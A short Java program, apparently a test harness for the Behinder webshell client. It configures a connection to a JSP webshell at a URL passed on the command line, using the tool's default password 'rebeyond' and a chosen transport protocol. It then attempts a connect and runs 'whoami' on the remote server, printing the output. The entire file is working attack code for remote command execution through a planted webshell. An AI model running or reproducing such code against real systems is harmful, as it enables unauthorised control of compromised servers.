import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** JSP B 版 × 传输协议 id=41：doConnect 失败也继续测 runCmd */
public class WireJsp2 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "jsp");
        sh.put("password", "rebeyond");
        sh.put("transProtocolId", 41);
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        try {
            System.out.println("[1] doConnect = " + svc.doConnect());
        } catch (Throwable t) {
            System.out.println("[1] doConnect ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
        try {
            JSONObject r = svc.runCmd("whoami", "C:/");
            System.out.println("[2] runCmd whoami: status=" + r.optString("status")
                    + " msg=[" + r.optString("msg").trim().replace("\r", "") + "]");
        } catch (Throwable t) {
            System.out.println("[2] runCmd ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
    }
}
